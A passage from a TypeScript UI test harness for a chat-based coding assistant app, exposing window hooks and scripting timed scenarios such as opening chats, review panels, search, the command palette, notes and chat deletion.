          projectId: `q${String(i)}`,
          lastKnownPath:
            `D:\\work\\${String(i)}-${"notes-folder-".repeat(16)}`.slice(
              0,
              200,
            ),
        })),
      ],
    }),
  ]);
  void store.newChatIn("D:\\work\\notes");
}
// Lets a layout check deliver a notification, or c1's next event, in the middle of its steps.
Object.assign(window, {
  pushToApp: (method: string, params: unknown) => {
    relay.push([note(method, params)]);
  },
  pushEvent: (...list: ChatEvent[]) => {
    relay.add(list);
  },
  missEvent: (...list: ChatEvent[]) => {
    relay.add(list, true);
  },
  setConnection: (state: "connected" | "reconnecting") => {
    relay.push([
      {
        kind: "connection",
        state,
        detail: state === "connected" ? { daemon: HELLO, notice: null } : null,
      },
    ]);
  },
  memoryWorld: world,
  askProject: () => {
    askProject();
    projectAsked = false;
  },
  openMemoryList: () => {
    const projectId = chats[0]?.projectId ?? PROJECT;
    store.openMemory({ kind: "project", projectId });
  },
  openChat: (chatId: string) => {
    store.openChat(chatId);
  },
  tallAsk: (rule: string, missed = false) => {
    relay.add([tallAsk(rule)], missed);
  },
});
createRoot(root).render(<App store={store} />);
if (
  !["empty", "key", "died", "connect-error"].includes(scenario) &&
  !scenario.startsWith("dreams-note-start")
) {
  soon(60, () => {
    const chat = /^(onboarding|draft|form)/.test(scenario) ? "ob" : "c1";
    store.openChat(query.get("chat") ?? chat);
  });
}
if (
  [
    "review-tall",
    "review-open",
    "review-whole",
    "review-loading",
    "review-failed",
    "review-left-out",
  ].includes(scenario)
) {
  soon(400, () => {
    store.toggleReviewSection(
      "c1",
      "r1",
      scenario === "review-whole" ? "diff" : "criticalPaths",
    );
  });
}
if (scenario.startsWith("folder-list")) {
  soon(400, () => {
    document.querySelector<HTMLElement>(".picked-up .fold")?.click();
  });
}
if (scenario === "folder-list-all") {
  soon(600, () => {
    document.querySelector<HTMLElement>(".picked-files .link")?.click();
  });
}
if (scenario === "stopped-rate") {
  soon(300, () => {
    store.draft("c1").appendRestored([{ origin: "typed", text: "Go on" }]);
    return store.submit("c1");
  });
}
if (notSent) {
  const send = (chatId: string, text: string) => {
    store.openChat(chatId);
    store.draft(chatId).appendRestored([{ origin: "typed", text }]);
    return store.submit(chatId);
  };
  soon(300, () => {
    const elsewhere = [
      send("c3", "Use the new logo"),
      send("c4", "Round to cents"),
    ];
    return Promise.all([...elsewhere, send("c1", "Also add a test")]);
  });
}
if (scenario === "newest") {
  soon(600, () => {
    const rows = document.querySelector(".rows");
    if (rows !== null) {
      rows.scrollTop = rows.scrollHeight - 4 * rows.clientHeight;
    }
    window.setTimeout(() => {
      relay.add([
        { type: "messageStarted", messageId: "newest", role: "model" },
        {
          type: "textDelta",
          messageId: "newest",
          partIndex: 0,
          text: "The tests pass now.",
        },
      ]);
    }, 200);
  });
}
if (isPictures(scenario)) {
  soon(300, () => {
    setUpPictures(scenario, store, pictures, (pending) => {
      const queued = { chatId: "c1", pending, returned: [], notice: null };
      relay.push([note("chat.queueChanged", queued)]);
    });
  });
}
if (["pictures-large", "pictures-delete"].includes(scenario)) {
  soon(900, () => {
    document.querySelector<HTMLElement>(".sent-picture")?.click();
  });
}
if (scenario === "pictures-delete") {
  soon(1100, () => {
    document
      .querySelector<HTMLElement>("dialog .actions button:last-child")
      ?.click();
  });
}
if (scenario === "rename") {
  soon(300, () => {
    store.startRename("c1");
    store.editRename("c1", "Backoff that honours Retry-After");
  });
}
if (scenario === "keys") {
  soon(300, () => {
    window.dispatchEvent(new KeyboardEvent("keydown", { key: "F1" }));
  });
}
if (scenario.startsWith("search")) {
  soon(400, () => {
    store.openSearch("backoff header");
  });
}
if (scenario.startsWith("changes")) {
  soon(600, () => {
    if (reviews) {
      store.openChanges(
        "c1",
        { kind: "card", cardId: "r1" },
        "crates/daemon/src/model.rs",
        null,
      );
      return;
    }
    if (gateCardWaits) {
      store.openChanges("c1", { kind: "held", taskId: "t2" }, null, null);
      if (scenario === "changes-over") {
        window.setTimeout(() => {
          relay.add([
            {
              type: "gateCardAnswered",
              cardId: "card1",
              answer: "keepWorking",
            },
          ]);
        }, 200);
      }
      return;
    }
    const first = {
      "changes-long": DEEP_PATH,
      "changes-hidden": "private/notes.md",
      "changes-many": "crates/part-250/src/lib.rs",
    }[scenario];
    store.openChanges(
      "c1",
      { kind: "finished", taskId: "t1" },
      first ?? "src/backoff.rs",
      null,
    );
  });
}
// The notes live in the page, so they are written as the user would.
if (NOTES_IN !== undefined) {
  soon(1300, () => {
    const write = (n: number) => {
      document.querySelectorAll<HTMLElement>("[data-at]")[n + 6]?.click();
      window.setTimeout(() => {
        const box =
          document.querySelector<HTMLTextAreaElement>(".note textarea");
        if (box === null) {
          return;
        }
        Object.getOwnPropertyDescriptor(
          HTMLTextAreaElement.prototype,
          "value",
        )?.set?.call(box, "Cap this at 60 seconds.");
        box.dispatchEvent(new Event("input", { bubbles: true }));
        if (scenario === "changes-note") {
          return;
        }
        box.dispatchEvent(
          new KeyboardEvent("keydown", {
            key: "Enter",
            ctrlKey: true,
            bubbles: true,
          }),
        );
        if (n + 1 < NOTES_IN) {
          window.setTimeout(write, 30, n + 1);
        } else if (scenario === "changes-leave") {
          store.leaveChanges();
        } else if (scenario === "changes-moved") {
          relay.add([{ type: "taskState", taskId: "t9", state: "running" }]);
        }
      }, 30);
    };
    write(0);
  });
}
if (scenario.startsWith("find")) {
  soon(600, () => {
    store.openFind(
      { "find-code": "let wait", "find-result": "line 7" }[scenario] ??
        "backoff",
    );
  });
}
if (scenario.startsWith("files")) {
  soon(500, () => {
    const box = document.querySelector<HTMLTextAreaElement>(".composer-text");
    box?.focus();
    box?.setRangeText("Look at @mo", 0, 0, "end");
    box?.dispatchEvent(new InputEvent("input", { inputType: "insertText" }));
  });
}
if (scenario.startsWith("palette")) {
  soon(300, () => {
    window.dispatchEvent(
      new KeyboardEvent("keydown", { key: "k", ctrlKey: true }),
    );
  });
  soon(500, () => {
    const words = { "palette-text": "se", "palette-none": "zebra" }[scenario];
    const box = document.querySelector<HTMLInputElement>(".palette > input");
    if (words !== undefined && box !== null) {
      Object.getOwnPropertyDescriptor(
        HTMLInputElement.prototype,
        "value",
      )?.set?.call(box, words);
      box.dispatchEvent(new Event("input", { bubbles: true }));
    }
    if (scenario === "palette-offline") {
      relay.push([{ kind: "connection", state: "reconnecting", detail: null }]);
    }
  });
}
if (scenario === "clash-brought") {
  soon(400, () => {
    relay.add([BROUGHT]);
  });
}
if (scenario === "clash-chosen") {
  soon(400, () => {
    store.pickVersion("c1", LONG_CLASHES, "svapna");
  });
}
if (scenario === "many-notices") {
  soon(300, () => {
    relay.push([
      rulesStatus(
        Array.from({ length: 40 }, (_, i) => ({
          change: "added",
          ruleId: `n${String(i)}`,
          rule: `run tool-${String(i)} *`,
        })),
      ),
    ]);
    store.askDelete("c2");
    return store
      .readDeletePreview()
      .then(() => store.confirmDelete())
      .then(() => {
        relay.push([
          { kind: "connection", state: "reconnecting", detail: null },
        ]);
      });
  });
}
if (isMemory(scenario)) {
  soon(200, () => world.start(store));
}
if (dreams !== null) {
  soon(300, () => dreams.start(store));
}
if (scenario === "auto-notice") {
  soon(300, () => {
    store.openProjectNotice(PROJECT, true);
  });
}
if (scenario.startsWith("project-question")) {
  soon(300, askProject);
}
if (scenario === "deleted") {
  soon(300, () => {
    relay.push([note("chat.deleted", { chatId: "c1" })]);
  });
}
if (scenario === "delete") {
  soon(200, () => {
    store.askDelete("c2");
  });
}
if (scenario.startsWith("form")) {
  soon(300, () => {
    store.openDraft("c1", { chatId: "ob", seq: 4, proposal: PROPOSAL });
  });
}
if (scenario.startsWith("settings")) {
  soon(200, () => {
    store.openSettings(PROJECT);
  });
}
tellWhenReady();
